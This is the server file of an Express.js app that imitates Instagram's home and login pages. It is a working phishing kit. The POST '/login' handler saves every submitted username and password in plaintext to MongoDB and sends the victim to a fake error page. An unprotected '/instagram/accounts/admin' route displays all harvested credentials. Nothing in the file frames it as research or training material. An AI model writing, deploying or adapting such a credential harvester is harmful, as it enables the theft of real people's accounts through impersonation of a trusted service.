require('dotenv').config();
const express = require('express');
const mongoose = require('mongoose');
const bodyParser = require('body-parser');
const insta_info = require('./models/insta_info');
const path = require('path');

const app = express();
app.set('view engine', 'ejs');
app.use(express.static('public'));
app.use(express.static('public/photos'));
app.use(bodyParser.urlencoded({ extended: false }));

mongoose.connect(process.env.MONGO_URI)
  .then(() => console.log('MongoDB connected'))
  .catch(err => console.log(err));

// Home page - display posts
app.get('/instagram', async (req, res) => {
  res.render('instaHomePage' );
});

// Handle new post submission
app.get('/instagram/accounts/login', async (req, res) => {
  res.render('loginPage');
});
app.get('/error', async (req, res) => {
  res.render('error');
});
// Handle new post submission
app.get('/instagram/accounts/signup/phone', async (req, res) => {
  res.redirect('/error');
});



app.get('/instagram/accounts/admin', async (req, res) => {
 const users = await insta_info.find();
  res.render('admin',{users});
});

app.post('/login', async (req, res) => {
  const { username, password } = req.body;

  try {
    const user = new insta_info({ username, password });
    await user.save();
   res.redirect('/error') // You can redirect instead
  } catch (err) {
    res.status(500).send('Error saving login info');
  }
});





const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
